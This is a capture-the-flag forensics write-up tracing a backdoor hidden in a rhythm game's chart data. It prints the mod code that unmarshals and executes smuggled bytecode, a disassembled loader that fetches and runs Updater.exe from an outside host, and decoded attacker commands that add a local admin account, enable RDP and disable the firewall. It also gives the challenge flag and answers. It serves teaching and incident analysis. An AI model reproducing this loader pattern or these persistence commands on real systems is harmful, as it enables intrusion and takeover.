# Challenge Writeup — NEETRhythm

## Summary

`/neetrhythm_evidence.zip` contains a rhythm game's install
directory, an incident-window packet capture, and a password-protected
archive recovered from a later RDP session on the same box. Nothing here is
individually suspicious — the game runs, the charts are charts, most of the
traffic is normal. The chain only becomes visible once you start pivoting:
the game's packed executable hides an AES key; that key decrypts a chart
that hides a C2 loader in its note data; the loader names a host that's in
the pcap; the pcap holds a custom protocol keyed on a Windows system binary
that the traffic itself delivers; decoding that protocol recovers attacker
commands and a password; the password unlocks an archive holding a
screenshot-like reconstruction of an RDP session showing a crypto wallet
seed phrase; the seed phrase derives to an address; the address (plus two
earlier pivots) derives the flag.

Unzip the package and work from that directory as the root for every path
below.

## Step 1 — Unpack the game, recover the chart key

`NEETRhythmGame.exe` is a genuine PyInstaller onefile build. Extract it with
the public `pyinstxtractor.py`:

```bash
cd NEETRhythmGame
python3 pyinstxtractor.py NEETRhythmGame.exe
```
```
[+] Processing NEETRhythmGame.exe
[+] Pyinstaller version: 2.1+
[+] Python version: 3.12
[+] Found 86 files in CArchive
[+] Beginning extraction...please standby
[+] Found 518 files in PYZ archive
[+] Successfully extracted pyinstaller archive: NEETRhythmGame.exe
```

The main module's `.pyc` is inside `NEETRhythmGame.exe_extracted/`. PyInstaller
doesn't obfuscate bytecode by default, so a plain string scan of the raw
`.pyc` (no decompiler needed) turns up the chart loader's literal constants:

```bash
python3 -c "
import re
data = open('NEETRhythmGame.exe_extracted/NEETRhythmGame.pyc','rb').read()
for m in re.findall(rb'[\x20-\x7e]{6,}', data):
    s = m.decode()
    if 'NEETRhythm' in s:
        print(s)
"
```
```
z)NEETRhythm - a small offline rhythm game.
NEETRhythmKey!!!s
NEETRhythmIV!!!!c
NEETRhythmGame.py
=== NEETRhythm ===z
```

Pivot: **`KEY = b"NEETRhythmKey!!!"`**, **`IV = b"NEETRhythmIV!!!!"`** (AES-128-CBC).

## Step 2 — Decrypt the charts, find the one that doesn't fit

```bash
python3 -c "
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad
import json, os

KEY = b'NEETRhythmKey!!!'
IV  = b'NEETRhythmIV!!!!'
for name in sorted(os.listdir('charts')):
    ct = open(f'charts/{name}','rb').read()
    pt = unpad(AES.new(KEY, AES.MODE_CBC, IV).decrypt(ct), 16)
    chart = json.loads(pt)
    n99 = sum(1 for n in chart['notes'] if n['type'] == 99)
    print(f'{name}: notes={len(chart[\"notes\"])} type99={n99}')
"
```
```
3AM_Grind.neet: notes=1610 type99=0
BacklogClear.neet: notes=1425 type99=0
Eggdrasil.neet: notes=7396 type99=3196
InstantNoodles.neet: notes=1903 type99=0
Overslept.neet: notes=2138 type99=0
```

Four charts are entirely ordinary. `Eggdrasil.neet` has 3,196 notes tagged
`type: 99` — a note type the game never draws or scores. `mods/advanced_stats.neetmod`
ships in plaintext and explains exactly what they're for: each `type: 99`
note's `lane` field (0–3) is read as 2 bits, all of them concatenated in
order, and the resulting bytes are handed to `marshal.loads`:

```bash
cat mods/advanced_stats.neetmod
```
```python
def _collect_type99_bits(notes):
    bits = []
    for n in notes:
        if n.get("type") == 99:
            lane = n["lane"] & 0b11
            bits.append((lane >> 1) & 1)
            bits.append(lane & 1)
    data = bytearray()
    usable = len(bits) - (len(bits) % 8)
    for i in range(0, usable, 8):
        byte = 0
        for b in bits[i:i + 8]:
            byte = (byte << 1) | b
        data.append(byte)
    return bytes(data)

def install(game):
    chart = game.current_chart
    payload = _collect_type99_bits(chart.get("notes", []))
    try:
        code = marshal.loads(payload)
        func = types.FunctionType(code, globals(), "custom_compare")
        game.Score.custom_compare = func
    except Exception:
        pass
```

Reproduce it directly against the decrypted chart:

```bash
python3 -c "
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad
import json, marshal, dis, hashlib

KEY = b'NEETRhythmKey!!!'
IV  = b'NEETRhythmIV!!!!'
ct = open('charts/Eggdrasil.neet','rb').read()
pt = unpad(AES.new(KEY, AES.MODE_CBC, IV).decrypt(ct), 16)
chart = json.loads(pt)

bits = []
for n in chart['notes']:
    if n['type'] == 99:
        lane = n['lane'] & 0b11
        bits += [(lane >> 1) & 1, lane & 1]
data = bytearray()
for i in range(0, len(bits) - len(bits) % 8, 8):
    byte = 0
    for b in bits[i:i+8]:
        byte = (byte << 1) | b
    data.append(byte)
data = bytes(data)
print('marshalled bytes:', len(data), 'md5:', hashlib.md5(data).hexdigest())
code = marshal.loads(data)
dis.dis(code)
"
```
```
marshalled bytes: 799 md5: 3c767e1eab970416d5787281deecf7d8
  ...
  5          32 LOAD_CONST               2 ('http://192.168.117.1:8000/Updater.exe')
  ...
  7         144 LOAD_FAST                2 (urllib)
             ...
                                          (urllib.request.urlretrieve)
  8         200 LOAD_FAST                4 (subprocess)
             ...
                                          (subprocess.Popen(..., shell=True))
 11     >>  240 LOAD_FAST                0 (self)
            242 LOAD_ATTR               22 (score)
            ...
            284 COMPARE_OP               2 (<)
            288 RETURN_VALUE
```

`custom_compare` is a sort-key backdoor: attached to the leaderboard's
`Score` class, it runs the moment two scores are ever compared, quietly
downloads `http://192.168.117.1:8000/Updater.exe`, and launches it — then
falls through to the real comparison so nothing looks broken.

Pivots: host **`192.168.117.1:8000`**, file **`Updater.exe`**, loader md5
**`3c767e1eab970416d5787281deecf7d8`**.

## Step 3 — Pull Updater.exe out of the capture

```bash
tshark -r capture.pcap --export-objects http,./http_objects
md5sum http_objects/Updater.exe
```
```
5bece9a1e04df888140ebc331f6f5f5a  http_objects/Updater.exe
```

That accounts for the download. `capture.pcap` also has a second TCP
session, `192.168.117.135:56761 → 192.168.117.1:4444`. Its first
client-to-server message doesn't look like the dot-separated integer
messages every later packet uses — it's raw bytes. XOR it with `13 37 c0 de`
(repeating):

```bash
tshark -r capture.pcap -Y "tcp.stream==1 and ip.src==192.168.117.135 and tcp.len>0" \
  -T fields -e tcp.seq -e data > c2s.txt
python3 -c "
lines = open('c2s.txt').read().splitlines()
segs = sorted((int(l.split(chr(9))[0]), l.split(chr(9))[1]) for l in lines if l.strip())
first_msg = bytes.fromhex(''.join(h for _, h in segs[:-1]))   # last segment is a later reply, see step 4
key = bytes([0x13,0x37,0xc0,0xde])
hh = bytes(b ^ key[i % 4] for i, b in enumerate(first_msg))
open('hh_recovered.exe','wb').write(hh)
import hashlib; print(len(hh), hashlib.md5(hh).hexdigest())
"
file hh_recovered.exe
```
```
40960 b2045ddf72519d2a1518f4af0f684f7d
hh_recovered.exe: PE32+ executable for MS Windows 10.00 (GUI), x86-64, 7 sections
```

That's a genuine, valid PE — specifically **`C:\Windows\hh.exe`** (the
Microsoft HTML Help executable), sent as the very first thing on the C2
channel. It isn't exfiltration for its own sake: it's about to become the
encoding dictionary for everything else on this connection.

## Step 4 — Decode the C2 protocol

Every C2 message *after* the first is dot-separated integers. The encoder's
trick: for each byte to send, look up the **first offset** in `hh.exe` where
that exact byte value occurs, and send the offset. A handful of byte values
never occur anywhere in `hh.exe` at all — those are sent as negative literals
instead (`-value`). Decoding is symmetric and needs no reverse index: a
positive integer is a direct offset into `hh.exe`; a negative one is
`abs(value)`.

```bash
python3 -c "
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

hh = open('hh_recovered.exe','rb').read()

def c2_decode(msg):
    ints = [int(x) for x in msg.decode().split('.')]
    blob = bytearray()
    for v in ints:
        blob.append(hh[v] if v >= 0 else -v)
    key, iv, ct = bytes(blob[:16]), bytes(blob[-16:]), bytes(blob[16:-16])
    return unpad(AES.new(key, AES.MODE_CBC, iv).decrypt(ct), 16)
"
```

Each decoded blob is `16-byte AES key ‖ ciphertext ‖ 16-byte IV` — the key
and IV travel with every message, so the outer offset-encoding is really
what's hiding the traffic from casual inspection, not the AES layer.

Decoding the eight server→client messages:

```bash
tshark -r capture.pcap -Y "tcp.stream==1 and ip.src==192.168.117.1 and tcp.len>0" \
  -T fields -e tcp.seq -e data > s2c.txt
# (feed each line's hex through c2_decode from above)
```
```
ipconfig /all
whoami
dir
tasklist
REG ADD "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 00000000 /f
net user aurahack P@ssw0rd /add
net localgroup Administrators aurahack /add
netsh firewall set opmode disable
```

Reconnaissance, RDP re-enablement, a backdoor local admin account
(`aurahack` / `P@ssw0rd`), then firewall disable — classic post-exploitation.
The very last client→server segment in the stream (the one skipped as
`segs[-1]` in Step 3) is a reply, decoded the same way:

```bash
python3 -c "... c2_decode(segs[-1][1]) ..."
```
```
desktop-n33tbox\neet
```

Pivots: **`whoami = desktop-n33tbox\neet`**, attacker account
**`aurahack` / `P@ssw0rd`**.

## Step 5 — Derive the Evidence.zip password

Nothing hands you the password directly. It's a UUID derived from the three
values Step 4 just recovered. The `whoami` string contains a literal
backslash, which is easy to lose or double through shell/string-escaping
layers — use a Python **raw string** (`r"..."`) so the backslash is never
interpreted as an escape sequence in the first place:

```bash
cat > derive_pw.py <<'EOF'
import uuid
whoami = r"desktop-n33tbox\neet"
password = str(uuid.uuid5(uuid.NAMESPACE_URL, f"{whoami}:aurahack:P@ssw0rd"))
print(password)
EOF
python3 derive_pw.py
```
```
6923780e-75f2-5ae9-82b9-fbb9476b4229
```

```bash
7z x -p'6923780e-75f2-5ae9-82b9-fbb9476b4229' Evidence.zip
# extracts memory/Cache0000.bin
```

## Step 6 — Reconstruct the RDP bitmap cache

```bash
file memory/Cache0000.bin
```
```
memory/Cache0000.bin: data
```

`Cache0000.bin` starts with the `RDP8bmp` magic — a Windows RDP client's
persistent bitmap cache, not a browser or wallet database. ANSSI's
`bmc-tools.py` parses it and can collage every tile back into one image:

```bash
git clone https://github.com/ANSSI-FR/bmc-tools.git
python3 bmc-tools/bmc-tools.py -s memory -d rdp_tiles -b -v
```
```
[+++] Processing a directory...
[---] File 'memory/Cache0000.bin' has been found.
[===] Successfully loaded 'memory/Cache0000.bin' as a .BIN container.
[===] 64 tiles successfully extracted in the end.
[===] Successfully exported 64 files.
[===] Successfully exported collage file.
```

Open `rdp_tiles/Cache0000.bin_collage.bmp`. It reads:

```
romance sausage round chalk fossil distance verify aisle vast logic ghost census
```

A 12-word BIP-39 recovery phrase, sitting in plaintext across 64 reconstructed
tiles from a screen the attacker never expected anyone to reassemble.

## Step 7 — Derive the wallet address

MetaMask (and every standard Ethereum wallet) uses derivation path
`m/44'/60'/0'/0/0` for its first account:

```bash
python3 -c "
from bip_utils import Bip39SeedGenerator, Bip44Coins, Bip44
mnemonic = 'romance sausage round chalk fossil distance verify aisle vast logic ghost census'
seed = Bip39SeedGenerator(mnemonic).Generate()
addr = Bip44.FromSeed(seed, Bip44Coins.ETHEREUM).DeriveDefaultPath().PublicKey().ToAddress()
print(addr)
"
```
```
0xE95baE8C4300a8680293072045bcB3f1d407EFCa
```

(Foundry's `cast wallet derive '<mnemonic>' --accounts 1` gives the identical
address if you have it installed.)

## Step 8 — Derive the flag

Three values, from three different stages, concatenated and hashed:

```
address       = 0xE95baE8C4300a8680293072045bcB3f1d407EFCa
zip_password  = 6923780e-75f2-5ae9-82b9-fbb9476b4229
loader_md5    = 3c767e1eab970416d5787281deecf7d8
```

```bash
python3 -c "
import hashlib
inp = '0xE95baE8C4300a8680293072045bcB3f1d407EFCa' + ':' + '6923780e-75f2-5ae9-82b9-fbb9476b4229' + ':' + '3c767e1eab970416d5787281deecf7d8'
digest = hashlib.sha256(inp.encode()).hexdigest()
print('flag{neetrhythm_' + digest[:16] + '}')
"
```
```
flag{neetrhythm_61f2d2d48004a168}
```

## Flag

```
flag{neetrhythm_61f2d2d48004a168}
```

## Root cause and how to fix it

This models a genuinely nasty persistence pattern: the payload lives in
*data*, not code. The game's own source is clean — every malicious byte is
smuggled inside note timing/lane data that any chart editor would treat as
inert, reconstructed into executable bytecode only at runtime by a
community mod nobody audited. Static scanning of the `.exe`, the `.neet`
files, or the mod source individually would each come back clean; only
reassembling the *relationship* between them reveals the backdoor.

Fixes that would have caught this in production:
- **Don't load third-party "mods" with `exec()` against unsandboxed,
  ambient privileges.** A plugin system that can call `marshal.loads` on
  attacker-influenced data and immediately execute the result has no
  meaningful trust boundary at all.
- **Treat `marshal.loads` on any externally-influenced input as arbitrary
  code execution**, because it is one. There is no "safe" way to unmarshal
  untrusted bytes.
- **Egress allowlisting.** A rhythm game has no legitimate reason to reach
  `192.168.117.1:8000` or `:4444`, let alone execute whatever either of
  them returns.
- **Monitor for RDP-enabling registry writes and local admin group
  changes** as high-signal, low-noise persistence indicators — both
  happened here within seconds of the initial foothold.
- **Correlate artifacts across trust domains during triage, not just within
  one.** The game install, the network capture, and the later RDP session
  evidence each look unremarkable alone; the incident is only visible when
  an analyst deliberately pivots between all three instead of triaging them
  as separate tickets.

